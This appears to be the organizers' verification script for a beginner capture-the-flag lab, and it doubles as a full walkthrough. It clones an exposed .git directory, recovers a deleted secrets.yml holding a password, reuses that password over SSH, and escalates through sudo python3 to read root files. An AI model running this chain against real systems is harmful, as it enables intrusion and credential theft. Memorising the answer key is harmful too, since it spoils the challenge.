#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, same
# as every other box in this series -- including the real `git clone`
# against the exposed .git directory, run inside the guest against its
# own localhost:80 (only SSH is forwarded to the host, see boot-vm.sh).
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2216
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
DEPLOY_USER="ops-deploy"
DEPLOY_PASSWORD="CorpNimbus-Staging-88!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'cloudbreak-beginner-gitleak:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1-3: the live site (index, status, robots.txt hint) =="
F1=$(SSH "curl -s http://localhost/index.html" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
F2=$(SSH "curl -s http://localhost/status.html" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"
ROBOTS=$(SSH "curl -s http://localhost/robots.txt")
F3=$(echo "$ROBOTS" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"
echo "$ROBOTS" | grep -q "Disallow: /.git/" || { echo "robots.txt doesn't hint at /.git/" >&2; exit 1; }

echo "== Flag 4: a real 'git clone' against the exposed .git directory, then recovering secrets.yml from history =="
SSH "rm -rf /tmp/gitdump && git clone -q http://localhost/.git /tmp/gitdump"
COMMIT_COUNT=$(SSH "git -C /tmp/gitdump log --all --format=%H" | wc -l)
[ "$COMMIT_COUNT" -ge 2 ] || { echo "expected at least 2 commits in history, got $COMMIT_COUNT" >&2; exit 1; }
FIRST_COMMIT=$(SSH "git -C /tmp/gitdump log --all --format=%H" | tail -1)
SECRETS_YML=$(SSH "git -C /tmp/gitdump show ${FIRST_COMMIT}:secrets.yml")
F4=$(echo "$SECRETS_YML" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"
echo "$SECRETS_YML" | grep -q "$DEPLOY_PASSWORD" || { echo "leaked staging_db_password not found in recovered secrets.yml" >&2; exit 1; }
# Confirm secrets.yml is genuinely gone from the live working tree/HEAD
# (the whole point of the box) -- not just absent by coincidence.
HEAD_404=$(SSH "curl -s -o /dev/null -w '%{http_code}' http://localhost/secrets.yml")
[ "$HEAD_404" = "404" ] || { echo "secrets.yml is still live on the site (got $HEAD_404) -- removal commit didn't take" >&2; exit 1; }

echo "== Flag 5: the hidden-but-live admin panel, found via the leaked secret's own hint =="
F5=$(SSH "curl -s http://localhost/admin-x7f3/panel.html" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Flag 6: SSH foothold via the reused credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'cat user.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"

echo "== Flag 7: privesc hint in notes.txt =="
F7=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'cat notes.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Flag 8-10: the 'python3' GTFOBins escape (subprocess spawn), as ops-deploy =="
# Writes the payload to a file over the OUTER ssh session's own stdin
# (ssh forwards local stdin to the remote command by default), then
# the inner sshpass/ssh invocation just runs that file -- no Python
# code is ever embedded inline in a shell-quoted argument. This command
# already nests three levels deep (local -> outer provisioning SSH ->
# inner sshpass/ssh as ops-deploy); a Python string literal's own quote
# characters don't survive that many layers of shell quoting
# (confirmed directly: the embedded double quotes around "cat"/paths
# got silently stripped by an outer shell's own parsing, leaving Python
# a syntax error) -- a real file sidesteps the problem rather than
# trying to out-escape it.
escalate_via_python3() {
    local py="$1" outfile="/tmp/escalate_$$.py"
    SSH "cat > $outfile" <<< "$py"
    SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'sudo python3 $outfile'"
}
PY_READ='import subprocess; print(subprocess.run(["cat", "/var/log/deploy-audit.log"], capture_output=True, text=True).stdout, end="")'
F8=$(escalate_via_python3 "$PY_READ" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"
PY_ROOT='import subprocess; print(subprocess.run(["cat", "/root/decommission_notes.txt", "/root/root.txt"], capture_output=True, text=True).stdout, end="")'
ROOT_OUT=$(escalate_via_python3 "$PY_ROOT")
F9=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
check 9 "$F9"
F10=$(echo "$ROOT_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
